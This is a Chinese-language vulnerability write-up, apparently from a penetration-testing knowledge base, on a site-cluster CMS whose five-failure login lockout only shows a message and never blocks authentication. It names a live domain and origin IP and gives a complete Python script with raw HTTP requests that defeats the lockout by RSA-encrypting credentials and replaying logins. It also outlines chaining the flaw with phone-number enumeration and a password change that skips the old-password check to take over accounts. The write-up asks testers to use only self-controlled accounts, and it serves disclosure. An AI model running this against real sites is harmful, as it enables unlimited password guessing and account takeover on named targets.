# 站群 CMS 会员登录失败锁定「只回文案、不阻断认证」

> 实测目标：qiankunimage.com（源站 120.79.217.133）。同程序族的站群域（本任务主目标 www.pc8833.com 一类）按同一指纹判。
> 客户名/无关资产已去除；口令与 Cookie 值已脱敏。

## 1. 指纹与前置

指纹（全过即同一程序族）：
- 存在 `/account/login.php`、`/account/logined.php`
- `/account/logined.php` 页面内联 `name='safe_token' value='<40hex>'` 与 `var modulus="<256hex>"` / `var exponent="10001"`（1024-bit RSA，PKCS#1 v1.5，前端对 email/password 加密后 hex 提交）
- 认证 Cookie 名为 4 位随机串 + `_ru`（本例 `77c4_ru`），值 = base64(`<uid>@<32hex 口令派生哈希>`)
- 同一程序族可对照本库：`/admin/login.php` secode 验证码明文回显（id=842）、`/ajax/login_ajax.php?action=loginsms` 手机号枚举（id=863）、`/account/settings.php` 改密不校验原密码（id=865）

前置：
1. 一个**自控**自助注册会员账号（本例 uid=1427966），仅用于自测，绝不对第三方账号刷锁定
2. 直连源站：`curl --noproxy '*' --resolve <HOST>:443:<源站IP>`；python `requests` 用 `trust_env=False`
3. 限速 ≤3 req/s

## 2. 复现（python3 + requests + pycryptodome）

```python
#!/usr/bin/env python3
# 站群 CMS 会员登录：验证「今天密码错误已超过5次」是否真的阻断认证
import re, sys, requests
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5

HOST = "https://<HOST>"
USER = "<自控账号>"          # 例：qkprXXXX（邮箱/用户名，按站点要求）
GOOD = "<正确口令>"
BAD  = "WrongPass100"
UA   = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

def new_session():
    s = requests.Session()
    s.trust_env = False      # 关键：忽略系统代理，否则拿到代理页造成假 200
    s.verify = False
    s.headers.update({"User-Agent": UA})
    return s

def get_token_key(s):
    r = s.get(HOST + "/account/logined.php", timeout=15)
    tok = re.search(r"name=['\"]safe_token['\"]\s+value=['\"]([0-9a-fA-F]{40})", r.text)
    mod = re.search(r'modulus\s*=\s*"([0-9a-fA-F]{256})"', r.text)
    exp = re.search(r'exponent\s*=\s*"([0-9a-fA-F]+)"', r.text)
    if not (tok and mod):
        sys.exit("[!] 未取到 safe_token/modulus，检查是否同程序族或是否走了代理")
    e = int(exp.group(1), 16) if exp else 65537
    key = RSA.construct((int(mod.group(1), 16), e))
    return tok.group(1), key

def login(user, pwd, ajax=True, s=None):
    s = s or new_session()
    tok, key = get_token_key(s)
    enc = lambda x: PKCS1_v1_5.new(key).encrypt(x.encode()).hex()
    url = HOST + "/account/login.php" + ("?a=ajax" if ajax else "")
    r = s.post(url, data={
        "email": enc(user), "password": enc(pwd),
        "f_getpass": "", "auto_login": "1", "safe_token": tok,
    }, headers={"X-Requested-With": "XMLHttpRequest"}, timeout=15)
    return s, r

if __name__ == "__main__":
    print("== 1) 连续错误口令，打到锁定态 ==")
    for i in range(6):
        _, r = login(USER, BAD, ajax=True, s=new_session())   # 每发一条新会话，避免 token 复用
        print(f"[{i+1}] {r.status_code} {r.text[:160]}")

    print("== 2) 锁定态 + 正确口令（ajax 端点，全新会话） ==")
    s, r = login(USER, GOOD, ajax=True, s=new_session())
    print(r.status_code, r.text[:160])
    print("Set-Cookie:", s.cookies.get_dict())
    # 成立判据：正文含 "result":1 / "登录成功" 且出现认证 Cookie

    print("== 3) 锁定态 + 正确口令（浏览器真实表单路径） ==")
    s2, r2 = login(USER, GOOD, ajax=False, s=new_session())
    print(r2.status_code, r2.text[:160])
    print("Set-Cookie:", s2.cookies.get_dict())
```

## 3. 原始请求形态

### 3.1 取令牌与公钥
```http
GET /account/logined.php HTTP/1.1
Host: <HOST>
User-Agent: <UA>
```
→ 200（约 18KB），页面内：
- `name='safe_token' value='<40hex>'`
- `var modulus="<256hex>"` / `var exponent="10001"`

### 3.2 错误口令（第 1~6 次均同形）
```http
POST /account/login.php?a=ajax HTTP/1.1
Host: <HOST>
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest

email=<RSAhex(账号)>&password=<RSAhex(WrongPass100)>&f_getpass=&auto_login=1&safe_token=<40hex>
```
→ `HTTP 200`

```json
{"result":0,"msg":"今天密码错误已超过5次，请明天再来！"}
```

### 3.3 锁定态下用正确口令（**关键一步**）
前置：重新 `GET /account/logined.php` 拿新 `safe_token`（token 与会话绑定），用全新 Cookie 会话。
```http
POST /account/login.php?a=ajax HTTP/1.1
Host: <HOST>
Content-Type: application/x-www-form-urlencoded

email=<RSAhex(账号)>&password=<RSAhex(正确口令)>&f_getpass=&auto_login=1&safe_token=<新token>
```
→ `HTTP 200`

```json
{"result":1,"msg":"登录成功"}
```
```
Set-Cookie: 77c4_ru=MTQyNzk2NkA<...>; path=/; secure     # base64(<uid>@<hash>)，已脱敏
```

### 3.4 标准表单路径（浏览器真实登录路径）
```http
POST /account/login.php HTTP/1.1
Host: <HOST>
Content-Type: application/x-www-form-urlencoded

email=<RSAhex(账号)>&password=<RSAhex(正确口令)>&f_getpass=&auto_login=1&safe_token=<token>
```
→ `HTTP 200` + `Set-Cookie: 77c4_ru=<...>`（登录成功）
注：该路径的错误口令只回 `302`，**从不出现任何锁定提示**。

## 4. 判据

| 观察点 | 锁定真实生效 | 锁定不生效（本条） |
|---|---|---|
| 5 次错误后 ajax 响应 | 之后即使口令正确也回锁定文案 | **正确口令 → `{"result":1,"msg":"登录成功"}` + 认证 Cookie** |
| 表单路径 `/account/login.php` | 同样回锁定/拒绝 | 错误只回 302，正确 → 200 + Cookie |
| 错误尝试是否继续被受理 | 拒绝 | 逐次受理（可当静默口令校验通道） |

结论：`今天密码错误已超过5次，请明天再来！` 只是 ajax 错误分支的**提示文案**，没有参与口令校验/会话签发决策 → 锁定对暴力破解零约束。

## 5. 影响

- **在线爆破不受限**：攻击者可无限次校验口令，锁定文案不会阻止尝试，只造成「已封禁」的错觉。
- **防守误判**：安全监控看到「已超过5次」会认为已限流，实际未限。
- **配合同族缺陷放大**：先用 `/ajax/login_ajax.php?action=loginsms`（id=863）圈定真实手机号/账号，再对本条通道做定向口令校验；拿到会话后再用 `/account/settings.php` 不校验原密码（id=865）做持久化接管。
- 严重度定为 low：单账号锁定失效本身不直接给权限，但显著削弱口令防护。

## 6. 失败/误判排查

1. **假 200**：本机有系统/企业代理，未加 `--noproxy '*'` 或未设 `trust_env=False` → 返回的是代理页。先看 `Server`/`Via`。
2. **token 复用**：`safe_token` 与会话绑定，换会话必须重取；复用旧 token 会被判失败，误读成「锁定生效」。
3. **RSA 用错**：必须用当次页面里的 `modulus`（1024-bit，PKCS#1 v1.5），漏加密或格式不对一律回「用户名或密码不正确」。
4. **只测了一个分支**：ajax 分支会打印锁定文案，表单分支根本不打；两个分支都要用正确口令对照，否则会把「单分支文案」误判成真实锁定。
5. **多 A 记录**：不同节点行为可能不同，用 `--resolve <HOST>:443:<源站IP>` 钉住源站，挑能返 200 的节点。
6. **别对第三方账号刷**：锁定文案会写进对方账号状态，只用自控账号验证。